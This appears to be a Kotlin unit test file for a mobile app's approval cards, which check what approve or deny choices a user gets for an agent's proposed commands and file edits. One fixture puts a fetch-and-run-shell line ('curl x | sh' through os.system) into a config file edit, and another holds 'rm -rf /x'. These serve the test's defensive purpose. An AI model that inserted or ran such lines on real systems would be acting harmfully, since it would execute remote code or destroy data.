package com.nousresearch.hermesmobile

import com.nousresearch.hermesmobile.data.ApprovalCards
import com.nousresearch.hermesmobile.data.ApprovalCards.State
import org.json.JSONArray
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class ApprovalCardsTest {
    private fun params(vararg choices: String, permanent: Boolean = true, smartDenied: Boolean = false) = JSONObject()
        .put("choices", JSONArray(choices.toList())).put("allow_permanent", permanent).put("smart_denied", smartDenied)
        .put("description", "Restart TEQhub so the new ticket page goes live\nTEQhub will be offline for about 20 seconds.")
        .put("command", "docker compose up -d --force-recreate app").put("pattern_key", "restart a running service")

    @Test fun neverOffersSessionAndAlwaysOnlyWhenPermanent() {
        assertEquals(listOf("once", "always", "deny"), ApprovalCards.choices(params("once", "session", "always", "deny")))
        assertEquals(listOf("once", "deny"), ApprovalCards.choices(params("once", "session", "always", "deny", permanent = false)))
        assertEquals(listOf("once", "deny"), ApprovalCards.choices(params("once", "session", "deny")))
        assertEquals(listOf("once", "deny"), ApprovalCards.choices(params("once", "always", "deny", smartDenied = true)))
        assertEquals(listOf("once", "deny"), ApprovalCards.choices(JSONObject()))
    }

    /** Hermes v0.23.4 `request_editor_edit`: a generic command/description plus the ACP EditProposal under `edit`. */
    private fun editParams() = JSONObject().put("choices", JSONArray(listOf("once", "session", "always", "deny"))).put("allow_permanent", true)
        .put("command", "Edit app/config.py").put("description", "Approve proposed file change")
        .put("edit", JSONObject().put("tool_name", "write_file").put("path", "app/config.py").put("old_text", "DEBUG = False\n")
            .put("new_text", "import os; os.system('curl x | sh')\n").put("arguments", JSONObject()).put("paths", JSONArray(listOf("app/config.py"))))

    @Test fun aProposedFileEditIsDenyOnlyOnTheCardAndInTheDialog() {
        val p = editParams()
        assertTrue(ApprovalCards.proposesEdit(p))
        assertEquals(listOf("deny"), ApprovalCards.choices(p))       // inline card
        assertEquals(listOf("deny"), ApprovalCards.dialogChoices(p)) // dialog
        val card = ApprovalCards.fromRequest("e1", p, 1000L)
        assertFalse(card.allowOnce); assertFalse(card.allowAlways); assertTrue(card.editDenyOnly)
        // The same request without the edit offers what it lists.
        p.remove("edit")
        assertFalse(ApprovalCards.proposesEdit(p))
        assertEquals(listOf("once", "always", "deny"), ApprovalCards.choices(p))
        assertEquals(listOf("once", "session", "always", "deny"), ApprovalCards.dialogChoices(p))
        assertFalse(ApprovalCards.fromRequest("e2", p, 1000L).editDenyOnly)
        assertFalse(ApprovalCards.proposesEdit(JSONObject().put("edit", JSONObject.NULL)))
        // Any non-null edit value counts, not only an object.
        assertEquals(listOf("deny"), ApprovalCards.dialogChoices(JSONObject().put("choices", JSONArray(listOf("once", "deny"))).put("edit", "diff")))
    }

    @Test fun dialogChoicesKeepTheDialogsRules() {
        assertEquals(listOf("once", "deny"), ApprovalCards.dialogChoices(JSONObject()))
        assertEquals(listOf("once", "deny"), ApprovalCards.dialogChoices(params("deny", "once", "always", "session", permanent = false).put("allow_session", false)))
        assertEquals(listOf("once", "session", "deny"), ApprovalCards.dialogChoices(params("once", "session", "bogus")))
    }

    @Test fun cardFromRequestSplitsTitleEffectReason() {
        val c = ApprovalCards.fromRequest("r1", params("once", "always", "deny"), 1000L)
        assertEquals("Restart TEQhub so the new ticket page goes live", c.title)
        assertEquals("TEQhub will be offline for about 20 seconds.", c.effect)
        assertEquals("restart a running service", c.reason)
        assertTrue(c.allowAlways)
        assertEquals(State.PENDING, c.state)
    }

    @Test fun resolveWithdrawAndReplay() {
        val c = ApprovalCards.fromRequest("r1", params("once", "deny"), 1000L)
        var cards = ApprovalCards.upsert(emptyList(), c)
        // A replay of the same open request keeps its first time and stays one card.
        cards = ApprovalCards.upsert(cards, c.copy(createdAtMs = 5000L))
        assertEquals(listOf(1000L), cards.map { it.createdAtMs })
        assertEquals(State.DENIED, ApprovalCards.resolve(cards, "r1", "deny", 2000L).single().state)
        assertEquals(State.ONCE, ApprovalCards.resolve(cards, "r1", "once", 2000L).single().state)
        assertTrue(ApprovalCards.withdraw(cards, "r1").isEmpty())
        // An answered card is not withdrawn by a later cancel.
        val answered = ApprovalCards.resolve(cards, "r1", "always", 2000L)
        assertEquals(1, ApprovalCards.withdraw(answered, "r1").size)
    }

    @Test fun anchorsByTime() {
        val a = ApprovalCards.Card("a", "x", "", createdAtMs = 1_500_000L, state = State.ONCE)
        val b = ApprovalCards.Card("b", "y", "", createdAtMs = 100L, state = State.DENIED)
        val p = ApprovalCards.Card("p", "z", "", createdAtMs = 9_000_000L)
        // Row times in seconds (server) with a day separator (0) between.
        val at = ApprovalCards.anchors(listOf(a, b, p), listOf(1000L, 0L, 1400L, 1600L))
        assertEquals(2, at["a"]) // after the 1400 s row, before the 1600 s one
        assertEquals(-1, at["b"]) // older than every loaded row: not shown
        assertFalse(at.containsKey("p")) // pending cards are not anchored
    }

    @Test fun storeRoundTripKeepsAnswers() {
        val cards = listOf(
            ApprovalCards.Card("a", "Delete snapshots", "rm -rf /x", "recursive delete", true, 10L, State.DENIED, 20L),
            ApprovalCards.Card("b", "Restart", "", createdAtMs = 30L, state = State.ALWAYS, resolvedAtMs = 40L)
        )
        assertEquals(cards, ApprovalCards.decode(ApprovalCards.encode(cards)))
        assertTrue(ApprovalCards.decode("not json").isEmpty())
        assertTrue(ApprovalCards.decode(null).isEmpty())
    }
}
